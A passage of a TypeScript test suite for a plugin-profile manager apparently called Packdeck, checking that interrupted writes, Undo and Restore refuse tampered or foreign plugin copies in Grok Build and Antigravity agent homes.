  test(`a managed generated plugin ${name} ${hashed ? "is handed a hash for Grok Build" : "is handed none"}`, (t) => {
    const { homes, plugin } = withRunner(t, () => {});
    let changed = false;
    // The folder is digested once to compare it with what the payload check saw and again before the copy is taken; an edit
    // between those two reads is the one a second baseline would accept.
    let payloadRead = false;
    let passes = 0;
    let first = "";
    const read = fs.readFileSync;
    t.mock.method(fs, "readFileSync", (...args: Parameters<typeof fs.readFileSync>) => {
      const stack = new Error().stack!;
      if (String(args[0]).startsWith(plugin)) {
        if (stack.includes("readPayload")) payloadRead = true;
        else if (payloadRead && stack.includes("writeDigest")) {
          if (first === "") first = String(args[0]);
          if (String(args[0]) === first) passes += 1;
          if (edit && !changed && passes === 2) {
            changed = true;
            fs.appendFileSync(first, "\n");
          }
        }
      }
      return read(...args);
    });
    const verified = new Map<string, string>();
    refreshUndoPlugins(homes.packdeck, homes.packdeck, true, verified);
    t.mock.restoreAll();
    assert.equal(changed, edit);
    assert.equal(verified.has("pd-work"), hashed);
  });
}

// Intent: the rebuild after a withdrawal is kept pending until it is done, so a refusal or stop part way through is retried by
// the next write, and a generated folder Packdeck cannot show it wrote is never rewritten or removed by it.
test("a rebuild that fails after recovery stays pending until it finishes, and leaves a folder Packdeck did not write alone", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const stranger = path.join(homes.packdeck, "generated", "marketplace", "plugins", "someone-elses");
  fs.mkdirSync(stranger, { recursive: true });
  fs.writeFileSync(path.join(stranger, "plugin.json"), '{"name":"someone-elses"}\n');
  // A copy of a former Packdeck plugin: its parts list is Packdeck's own, but nothing published it as Packdeck's.
  fs.writeFileSync(path.join(stranger, ".mcp.json"), "{}\n");
  fs.writeFileSync(path.join(stranger, ".packdeck-parts.json"), JSON.stringify({ parts: [{ id: "gone", hash: "gone" }] }));
  const ledger = path.join(homes.packdeck, "approvals.json");
  const blocked = { ledger: true, rebuild: true, commit: false };
  const pending = path.join(homes.packdeck, ".plugin-write.json");
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.ledger && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    if (!blocked.ledger && blocked.rebuild && String(to).startsWith(plugin)) throw new Error("could not rebuild the plugin");
    if (blocked.commit && String(to) === pending && fs.readFileSync(String(from), "utf8").includes('"phase":"committed"')) throw new Error("could not save the commit");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const next = path.join(homes.packdeck, "next-plugin");
    fs.cpSync(plugin, next, { recursive: true });
    fs.writeFileSync(path.join(next, "later.txt"), "written by the interrupted set\n");
    replacePluginPath(plugin, next, { expected: writeDigest(plugin) });
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  blocked.ledger = false;
  assert.throws(() => engine.createProfile("Other"), (error: Error) => /could not rebuild the plugin/.test(error.message) && !/After finishing/.test(error.message));
  assert.equal(JSON.parse(fs.readFileSync(pending, "utf8")).refresh, true, "the rebuild is still owed");
  assert.equal(fs.readFileSync(ledger, "utf8").includes(id), false, "the withdrawn yes stays off the ledger meanwhile");
  assert.equal(fs.existsSync(plugin), false, "the plugin the rollback would have put back stays off its live path until it is rebuilt");
  blocked.rebuild = false;
  blocked.commit = true;
  assert.throws(() => engine.createProfile("Other"), /could not save the commit/);
  assert.equal(JSON.parse(fs.readFileSync(pending, "utf8")).refresh, true, "a commit that could not be saved leaves the rebuild owed");
  blocked.commit = false;
  // The write that finishes recovery refuses (that profile exists), and still says what recovery left alone, once.
  assert.throws(() => engine.createProfile("Work"), /After finishing an interrupted plugin write: Packdeck left .*someone-elses.* nothing shows Packdeck wrote it/);
  const done = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
  t.mock.restoreAll();
  assert.doesNotMatch(done.effects.join("\n"), /interrupted plugin write/, "said once");
  assert.equal(fs.existsSync(pending), false);
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false, "the part is out of the plugin once the rebuild finishes");
  assert.equal(fs.readFileSync(path.join(stranger, "plugin.json"), "utf8"), '{"name":"someone-elses"}\n', "a folder Packdeck did not write is left alone");
  assert.ok(fs.existsSync(path.join(stranger, ".mcp.json")), "its tool server is still there too");
});

// Intent: the owned Grok Build folder an interrupted write put back is rebuilt without a withdrawn part too, and the ledger,
// the generated plugin and that folder are each observed after a refusal and after the retry.
test("an interrupted write's owned Grok Build folder is rebuilt without a withdrawn part once the retry finishes", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  const folder = path.join(homes.grok, "plugins", "pd-work");
  engine.off("Work");
  fs.mkdirSync(homes.grok, { recursive: true });
  engine.allowPart(id, notes().hash);
  engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
  assert.ok(fs.existsSync(path.join(folder, ".mcp.json")), "Grok Build holds the server while it has a yes");
  const ledger = path.join(homes.packdeck, "approvals.json");
  const pending = path.join(homes.packdeck, ".plugin-write.json");
  const blocked = { ledger: true, grok: true };
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.ledger && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    if (!blocked.ledger && blocked.grok && String(to) === folder && path.basename(String(from)).startsWith(".pd-work.packdeck-")) throw new Error("could not rebuild the Grok Build folder");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const next = path.join(homes.grok, "plugins", ".next-copy");
    fs.cpSync(folder, next, { recursive: true });
    fs.writeFileSync(path.join(next, "later.txt"), "written by the interrupted set\n");
    replacePluginPath(folder, next, { expected: writeDigest(folder) });
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  blocked.ledger = false;
  assert.throws(() => engine.createProfile("Other"), /could not rebuild the Grok Build folder/);
  assert.equal(JSON.parse(fs.readFileSync(pending, "utf8")).refresh, true, "the rebuild is still owed after the refusal");
  assert.equal(fs.readFileSync(ledger, "utf8").includes(id), false, "the ledger stays without the yes");
  // After the refusal the owned Grok Build folder the rollback would have put back is off its live path until it is
  // rebuilt, with no half-made copy left.
  assert.equal(fs.existsSync(folder), false, "the owned Grok Build folder is withheld");
  assert.deepEqual(fs.readdirSync(path.dirname(folder)).filter((name) => name.includes(".packdeck-")), [], "no half-made copy is left");
  blocked.grok = false;
  engine.createProfile("Other");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false, "after the retry the generated plugin is out of the part");
  assert.equal(fs.existsSync(path.join(folder, ".mcp.json")), false, "the owned Grok Build folder is out of the part too");
  assert.equal(fs.existsSync(path.join(folder, "later.txt")), false);
  engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
  assert.equal(fs.existsSync(folder), false, "the rebuilt folder is still Packdeck's to remove");
});

// Intent: a Grok Build folder is never copied from a generated plugin the rebuild could not show Packdeck published.
test("the rebuild after a withdrawal does not copy a generated plugin it left alone into Grok Build", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  const folder = path.join(homes.grok, "plugins", "pd-work");
  engine.off("Work");
  fs.mkdirSync(homes.grok, { recursive: true });
  engine.allowPart(id, notes().hash);
  engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
  fs.rmSync(path.join(homes.packdeck, "generated", "published", "pd-work.json"));
  fs.writeFileSync(path.join(plugin, "foreign.txt"), "put here by someone else\n");
  const ledger = path.join(homes.packdeck, "approvals.json");
  const blocked = { on: true };
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.on && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    return rename(from, to);
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(id);
  blocked.on = false;
  engine.createProfile("Other");
  t.mock.restoreAll();
  assert.ok(fs.existsSync(path.join(plugin, "foreign.txt")), "the generated plugin nothing shows Packdeck wrote is left as it is");
  assert.equal(fs.existsSync(path.join(folder, "foreign.txt")), false, "and never copied into Grok Build");
});

// Intent: Undo of an ordinary Grok Build switch-off installs the folder only from a generated plugin it positively verified, and
// refuses one that changed or vanished.
test("Undo of a Grok Build switch-off refuses a generated plugin that changed or vanished", (t) => {
  for (const damage of ["changed", "vanished"] as const) {
    const { homes, engine, plugin } = withRunner(t, () => {});
    const folder = path.join(homes.grok, "plugins", "pd-work");
    fs.mkdirSync(homes.grok, { recursive: true });
    engine.off("Work");
    engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
    assert.ok(fs.existsSync(folder));
    const set = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
    assert.equal(fs.existsSync(folder), false);
    if (damage === "changed") fs.writeFileSync(path.join(plugin, "edited-outside.txt"), "not approved\n");
    else fs.rmSync(plugin, { recursive: true, force: true });
    assert.throws(() => engine.plugins.undo(set.id), /could not be verified|changed|no longer/, damage);
    assert.equal(fs.existsSync(folder), false, `${damage}: nothing reached Grok Build`);
  }
});

// Intent: the guards around Undo's copy of a generated plugin into Grok Build: a plugin that changes or vanishes after Undo
// verified it and before it is copied, or a copy that changes while it is made, is refused with nothing published. The damage is
// made at that boundary, so no earlier check can refuse it.
test("Undo of a Grok Build switch-off refuses a generated plugin that changes or vanishes between its check and its copy, and a copy that changes while it is made", (t) => {
  for (const damage of ["changed", "vanished", "copy changed"] as const) {
    const { homes, engine } = withRunner(t, () => {});
    const folder = path.join(homes.grok, "plugins", "pd-work");
    fs.mkdirSync(homes.grok, { recursive: true });
    engine.off("Work");
    engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
    const set = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
    const [copy, copyFile] = [fs.cpSync, fs.copyFileSync];
    let injected = false;
    t.mock.method(fs, "cpSync", (from: fs.PathLike, to: fs.PathLike, options?: fs.CopySyncOptions) => {
      if (damage !== "copy changed" && !injected && String(from) === path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work")) {
        injected = true;
        if (damage === "changed") fs.writeFileSync(path.join(String(from), "edited-outside.txt"), "not approved\n");
        else fs.rmSync(from, { recursive: true, force: true });
      }
      return copy(from, to, options);
    });
    t.mock.method(fs, "copyFileSync", (from: fs.PathLike, to: fs.PathLike, mode?: number) => {
      copyFile(from, to, mode);
      if (damage !== "copy changed" || injected || !String(to).startsWith(path.join(homes.grok, "plugins") + path.sep)) return;
      injected = true;
      fs.writeFileSync(path.join(path.dirname(String(to)), "edited-outside.txt"), "not approved\n");
    });
    assert.throws(() => engine.plugins.undo(set.id), { changed: /or while it was copied/, vanished: /ENOENT|or while it was copied/, "copy changed": /changed while it was made/ }[damage], damage);
    t.mock.restoreAll();
    assert.ok(injected, `${damage}: the change was made at the copy`);
    assert.equal(fs.existsSync(folder), false, `${damage}: nothing reached Grok Build`);
  }
});

// Packdeck does not install with agy, so a copy an earlier version installed is written here as that version left it: the
// generated plugin's folder and the ownership record taken from it.
function earlierCopy(home: string, agentHome: string): string {
  const copy = path.join(agentHome, "plugins", "pd-work");
  fs.cpSync(path.join(home, "generated", "marketplace", "plugins", "pd-work"), copy, { recursive: true });
  const state = loadState(home);
  const { key, custody } = grokCustodyOf(home, copy);
  assert.ok(custody, "the seeded copy can be identified");
  state.antigravityCopies = { ...state.antigravityCopies, [key]: custody };
  saveState(home, state);
  return copy;
}

// The stopped setting belongs to the replacement now, even when the replacement has no executable parts.
test("Undo leaves the setting of a same-name Antigravity replacement unchanged", (t) => {
  const launched: string[] = [];
  const { homes, engine } = withRunner(t, (_homes, agent) => launched.push(agent));
  const copy = earlierCopy(homes.packdeck, homes.gemini);
  const settings = path.join(homes.gemini, "config.json");
  const enabled = () => JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"].enabled;
  assert.equal(enabled(), true);
  const set = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
  assert.equal(enabled(), false);
  fs.renameSync(copy, path.join(homes.gemini, "previous-work"));
  fs.mkdirSync(copy);
  fs.copyFileSync(path.join(homes.gemini, "previous-work", "plugin.json"), path.join(copy, "plugin.json"));
  const original = fs.readFileSync(path.join(copy, "plugin.json"));
  const undone = engine.plugins.undo(set.id);
  assert.equal(enabled(), false);
  assert.equal(engine.status().profiles[0].on, true);
  assert.match(undone.effects.join("\n"), /not the one Packdeck installed/);
  assert.deepEqual(undone.commands, []);
  assert.deepEqual(fs.readFileSync(path.join(copy, "plugin.json")), original);
  assert.ok(!launched.includes("agy"));
});

// A same-name replacement that arrives after Undo prepared the settings must still keep its setting.
test("Undo refuses an Antigravity replacement that arrives at the settings write", (t) => {
  const launched: string[] = [];
  const { homes, engine } = withRunner(t, (_homes, agent) => launched.push(agent));
  const copy = earlierCopy(homes.packdeck, homes.gemini);
  const settings = path.join(homes.gemini, "config.json");
  const set = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
  const active = fs.readFileSync(settings);
  const rename = fs.renameSync;
  let replaced = false;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (replaced || to !== path.join(homes.packdeck, ".plugin-write.json")) return;
    const latest = (JSON.parse(fs.readFileSync(to, "utf8")) as { steps: { file: string; phase: string }[] }).steps.at(-1);
    if (latest?.file !== settings || latest.phase !== "prepared") return;
    replaced = true;
    const aside = path.join(homes.gemini, "previous-work");
    rename(copy, aside);
    fs.mkdirSync(copy);
    fs.copyFileSync(path.join(aside, "plugin.json"), path.join(copy, "plugin.json"));
  });
  assert.throws(() => engine.plugins.undo(set.id), /not the one Packdeck installed/);
  assert.equal(replaced, true);
  assert.deepEqual(fs.readFileSync(settings), active);
  assert.equal(engine.status().profiles[0].on, false);
  assert.equal(engine.plugins.history().sets[0].id, set.id);
  assert.ok(!launched.includes("agy"));
});

// Restore must be able to verify the same recorded copy after a transient read failure during Undo.
test("Undo retains verified Antigravity ownership when a copy cannot be read", (t) => {
  const launched: string[] = [];
  const { homes, engine } = withRunner(t, (_homes, agent) => launched.push(agent));
  engine.off("Work");
  const set = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
  // The install came with the set, so the record is newer than what History saved before it.
  const copy = earlierCopy(homes.packdeck, homes.gemini);
  const prior = loadState(homes.packdeck).antigravityCopies;
  assert.equal(Object.keys(prior ?? {}).length, 1);
  const manifest = path.join(copy, "plugin.json");
  const read = fs.readFileSync;
  const inaccessible = t.mock.method(fs, "readFileSync", (...args: Parameters<typeof fs.readFileSync>) => {
    if (args[0] === manifest) throw Object.assign(new Error("copy is temporarily unreadable"), { code: "EACCES" });
    return read(...args);
  });
  const undo = engine.plugins.undo(set.id);
  assert.deepEqual(loadState(homes.packdeck).antigravityCopies, prior);
  assert.match(undo.effects.join("\n"), /could not be read to confirm/);
  assert.deepEqual(undo.commands, []);
  inaccessible.mock.restore();
  const settings = path.join(homes.gemini, "config.json");
  const enabled = () => JSON.parse(fs.readFileSync(settings, "utf8")).plugins?.["pd-work"]?.enabled;
  assert.equal(enabled(), true);
  const notices = engine.restore();
  assert.ok(!notices.some((line) => line.includes("is not the one Packdeck installed")), notices.join("\n"));
  assert.equal(fs.existsSync(settings) ? enabled() : undefined, undefined);
  assert.ok(!launched.includes("agy"));
});

// Undo must preserve deferred Restore work and keep previous agent homes in the Parts audit (docs/plugin-parts.md).
test("Undo keeps a deferred Antigravity setting, backup and audit across an older set in another home", (t) => {
  const launched: string[] = [];
  const { homes } = withRunner(t, (_homes, agent) => launched.push(agent));
  const root = path.dirname(homes.packdeck);
  const first = { ...homes, gemini: path.join(root, "first-gemini") };
  const earlier = openEngine({ home: homes.packdeck, homes: first, allowRoots: [root], registerWithCli: false });
  const previousSettings = path.join(first.gemini, "config.json");
  fs.mkdirSync(first.gemini);
  const firstText = '{"theme":"light"}\n';
  fs.writeFileSync(previousSettings, firstText);
  const older = earlier.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
  assert.notEqual(fs.readFileSync(previousSettings, "utf8"), firstText);
  const other = { ...homes, gemini: path.join(root, "other-gemini") };
  const file = path.join(other.gemini, "config.json");
  const original = '{\n  "theme": "dark"\n}\n';
  fs.mkdirSync(other.gemini);
  fs.writeFileSync(file, original);
  const runner: CommandRunner = { run: (agent) => (launched.push(agent), success) };
  const later = openEngine({ home: homes.packdeck, homes: other, allowRoots: [root], registerWithCli: true, runner });
  const newest = later.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
  const copy = earlierCopy(homes.packdeck, other.gemini);
  const state = () => loadState(homes.packdeck);
  const book = () => Object.values(state().files).find((item) => item.path === file);
  const prior = book();
  const priorOwnership = state().antigravityCopies;
  assert.ok(prior?.backup);
  assert.equal(Object.keys(priorOwnership ?? {}).length, 1);
  const applied = fs.readFileSync(file);
  const read = fs.readFileSync;
  const inaccessible = t.mock.method(fs, "readFileSync", (...args: Parameters<typeof fs.readFileSync>) => {
    if (args[0] === path.join(copy, "plugin.json")) throw Object.assign(new Error("copy is temporarily unreadable"), { code: "EACCES" });
    return read(...args);
  });
  later.plugins.undo(newest.id);
  const held = book();
  assert.ok(held?.entries.some(({ pointer, wrote }) => pointer === "json:plugins/pd-work" && wrote === '{"enabled":true}'));
  const undone = earlier.plugins.undo(older.id);
  const manifest = path.join(copy, "plugin.json");
  const unreadable = "a plugin manifest Packdeck cannot read";
  const namesUnreadable = (effect: string) => effect.includes(unreadable) && effect.includes(manifest);
  assert.ok(undone.effects.some(namesUnreadable), undone.effects.join("\n"));
  assert.ok((earlier.parts() as Part[]).some((part) => part.id === unreadable && part.status === "still-active" && part.activeIn?.includes(manifest)));
  assert.equal(fs.readFileSync(previousSettings, "utf8"), firstText);
  assert.deepEqual(book(), held);
  assert.deepEqual(state().antigravityCopies, priorOwnership);
  assert.equal(fs.readFileSync(prior.backup, "utf8"), original);
  assert.deepEqual(fs.readFileSync(file), applied);
  inaccessible.mock.restore();
  later.restore();
  assert.equal(fs.readFileSync(file, "utf8"), original);
  assert.ok(!launched.includes("agy"));
});

// docs/plugin-parts.md requires naming a redirected historical home without inspecting its new destination.
test("Undo reports a redirected historical agent home without inspecting its cache", (t) => {
  const { homes, engine, plugin } = withRunner(t, () => {});
  const root = path.dirname(homes.packdeck);
  const parent = path.join(root, "old-agent-location");
  const other = { ...homes, gemini: path.join(parent, "gemini") };
  const otherEngine = openEngine({ home: homes.packdeck, homes: other, allowRoots: [root], registerWithCli: false });
  const older = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
  const copy = path.join(other.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  const newer = otherEngine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
  otherEngine.plugins.undo(newer.id);
  const moved = path.join(root, "saved-agent-location");
  const redirected = path.join(root, "redirected-location");
  fs.renameSync(parent, moved);
  fs.mkdirSync(path.join(redirected, "gemini"), { recursive: true });
  fs.symlinkSync(redirected, parent, "junction");
  const pathsRead: string[] = [];
  const lstat = fs.lstatSync;
  t.mock.method(fs, "lstatSync", (...args: Parameters<typeof fs.lstatSync>) => {
    const place = String(args[0]);
    if (place.startsWith(path.join(other.gemini, "plugins")) || place.startsWith(path.join(redirected, "gemini", "plugins"))) pathsRead.push(place);
    return lstat(...args);
  });
  const undone = engine.plugins.undo(older.id);
  const unchecked = "copies Packdeck cannot check, since a folder on the way to this agent home Packdeck wrote to is now a link or cannot be read";
  assert.ok(undone.effects.some((effect) => effect.includes(unchecked) && effect.includes(other.gemini)), undone.effects.join("\n"));
  assert.ok((engine.parts() as Part[]).some((part) => part.id === unchecked && part.activeIn?.includes(other.gemini)));
  assert.deepEqual(pathsRead, []);
});

// The library may be opened later with another Antigravity home; restoring a setting in the home Packdeck wrote to
// before still leaves the setting of a copy there that Packdeck did not install.
test("restore leaves the setting of an Antigravity copy Packdeck did not install in an earlier home", (t) => {
  const agyCalls: string[] = [];
  const { homes, plugin } = withRunner(t, (_homes, agent, args) => {
    if (agent === "agy") agyCalls.push(args.join(" "));
  });
  const settings = path.join(homes.gemini, "config.json");
  const setting = JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"];
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
  const elsewhere = { ...homes, gemini: path.join(path.dirname(homes.packdeck), "other-gemini") };
  const effects = openEngine({ home: homes.packdeck, homes: elsewhere, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false }).restore();
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins?.["pd-work"], setting);
  assert.ok(effects.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
  assert.deepEqual(agyCalls, []);
});

// The copy is checked once more at the settings write itself, after the work before it, so a copy replaced at that
// moment keeps Antigravity's setting as it is: neither a switch nor restore writes the file.
test("a switch or restore leaves Antigravity's setting when the copy is replaced at the write itself", (t) => {
  const { homes, engine, plugin } = withRunner(t, (homes, agent, args) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  });
  const settings = path.join(homes.gemini, "config.json");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let armed = false;
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (!armed || path.resolve(file) !== path.resolve(settings)) return;
      armed = false;
      fs.rmSync(copy, { recursive: true, force: true });
      fs.cpSync(plugin, copy, { recursive: true });
      fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
    },
  });
  const notWritten = new RegExp(`Antigravity's copy at .*pd-work is not the one Packdeck installed.*; Antigravity's settings were not written`);
  const on = fs.readFileSync(settings, "utf8");
  armed = true;
  assert.throws(() => hooked.off("Work"), notWritten);
  assert.equal(fs.readFileSync(settings, "utf8"), on);
  // Packdeck installs its own copy again, and restore meets the same replacement as it puts the setting back.
  fs.rmSync(copy, { recursive: true });
  engine.off("Work");
  engine.on("Work");
  const again = fs.readFileSync(settings, "utf8");
  armed = true;
  assert.throws(() => hooked.restore(), notWritten);
  assert.equal(fs.readFileSync(settings, "utf8"), again);
  assert.equal(fs.readFileSync(path.join(copy, "mine.txt"), "utf8"), "put here by hand");
});

// Packdeck keeps what it installed for each Antigravity home's own copy, so installing the profile in a second home
// leaves the first home's copy known as Packdeck's, and restore there still puts its settings back as they were.
test.skip("installing in a second Antigravity home keeps the first home's copy as Packdeck's", (t) => {
  const install = (gemini: string, agent: string, args: string[]) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  };
  const { homes } = withRunner(t, (homes, agent, args) => install(homes.gemini, agent, args));
  const settings = path.join(homes.gemini, "config.json");
  assert.ok(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], "Antigravity has a setting for the first copy");
  const elsewhere = { ...homes, gemini: path.join(path.dirname(homes.packdeck), "other-gemini") };
  const runner: CommandRunner = { run: (agent, args) => (install(elsewhere.gemini, agent, args), success) };
  const second = openEngine({ home: homes.packdeck, homes: elsewhere, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner });
  second.off("Work");
  second.on("Work");
  assert.ok(fs.existsSync(path.join(elsewhere.gemini, "plugins", "pd-work")), "the profile was installed in the second home");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const effects = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false }).restore();
  assert.ok(!effects.some((line) => line.startsWith(`Antigravity's copy at ${copy} `)), effects.join("\n"));
  // Packdeck created this settings file, so putting its setting back removes the file once nothing else is in it.
  assert.equal(fs.existsSync(settings), false, "Antigravity's settings are back to having no file");
});

test("an Antigravity copy changed in place or holding a link is left as it is", (t) => {
  const sent: string[] = [];
  const { homes, engine, plugin, notes } = withRunner(t, (_homes, agent) => { sent.push(agent); });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  const notice = `Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`;
  const id = notes().id;
  const nested = path.join(copy, "skills", "review-pr", "notes.txt");
  fs.writeFileSync(nested, "added by hand");
  assert.ok(engine.allowPart(id, notes().hash).effects.includes(notice));
  assert.equal(fs.readFileSync(nested, "utf8"), "added by hand");
  engine.denyPart(id);
  const link = path.join(copy, "linked");
  fs.symlinkSync(path.join(toolkit, "servers"), link, "junction");
  const effects = engine.allowPart(id, notes().hash).effects;
  assert.ok(effects.includes(notice), effects.join("\n"));
  assert.ok(fs.lstatSync(link).isSymbolicLink());
  assert.equal(fs.readFileSync(nested, "utf8"), "added by hand");
  assert.ok(!sent.includes("agy"));
});

test("an Antigravity copy replaced while the other agents update is left as it is", (t) => {
  const sent: string[] = [];
  let replace = false;
  const { homes, engine, plugin, notes } = withRunner(t, (homes, agent) => {
    sent.push(agent);
    const copy = path.join(homes.gemini, "plugins", "pd-work");
    if (agent === "codex" && replace) {
      replace = false;
      fs.rmSync(copy, { recursive: true, force: true });
      fs.cpSync(plugin, copy, { recursive: true });
      fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
    }
  });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  replace = true;
  const { effects } = engine.allowPart(notes().id, notes().hash);
  assert.ok(!sent.includes("agy"));
  assert.ok(effects.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
  assert.equal(fs.readFileSync(path.join(copy, "mine.txt"), "utf8"), "put here by hand");
});

// agy changes the Antigravity home under the account's home folder whatever Packdeck looks at, so when Packdeck is
// pointed at another Antigravity home it does not run agy, rather than change copies it would not check.
test("agy is not run while Packdeck looks at another Antigravity home", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  // On Windows the launcher requires an executable, so the stand-in answers differently from Packdeck's refusal.
  // On POSIX the script also leaves a marker if it starts.
  const bin = path.join(root, "bin");
  const marker = path.join(root, "agy-ran");
  fs.mkdirSync(bin);
  if (process.platform === "win32") fs.copyFileSync(path.join(process.env.SystemRoot ?? "C:\\Windows", "System32", "whoami.exe"), path.join(bin, "agy.exe"));
  else fs.writeFileSync(path.join(bin, "agy"), `#!/bin/sh\necho ran > '${marker}'\n`, { mode: 0o755 });
  useStandInPath(t, bin);
  const result = commandRunner({ ...process.env, PACKDECK_GEMINI_HOME: homes.gemini }, homes).run("agy", ["plugin", "install", path.join(root, "plugin")]);
  assert.equal(fs.existsSync(marker), false, "agy was not started");
  assert.equal(result.code, 1);
  assert.equal(result.stdout, "");
  assert.equal(result.stderr, "Packdeck did not run agy: it does not change what Antigravity has installed; installed copies may remain active");
});

// A copy is read under the limit a pack's files are read under, counting each file once whether it is listed, read or
// both, and a folder past that limit is named without being read whole.
// However often a copy's manifest names a folder again, it is listed and its files read once, so the reading limit
// bounds the work and not only what is counted.
test("a folder a copy's manifest names again and again is listed and read once", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  fs.mkdirSync(path.join(root, "commands"));
  fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "copy", commands: ["./commands", "commands/", "./commands/.", "commands/a.md", "./commands/a.md"] }));
  fs.writeFileSync(path.join(root, "commands", "a.md"), "---\ndescription: a\n---\nA\n");
  const listed: string[] = [];
  const read: string[] = [];
  const opendir = fs.opendirSync;
  const readFile = fs.readFileSync;
  t.mock.method(fs, "opendirSync", (folder: string, ...rest: []) => (listed.push(path.relative(root, folder)), opendir(folder, ...rest)));
  t.mock.method(fs, "readFileSync", (file: string, ...rest: []) => (read.push(path.relative(root, String(file))), readFile(file, ...rest)));
  readPayload(folderSource(root));
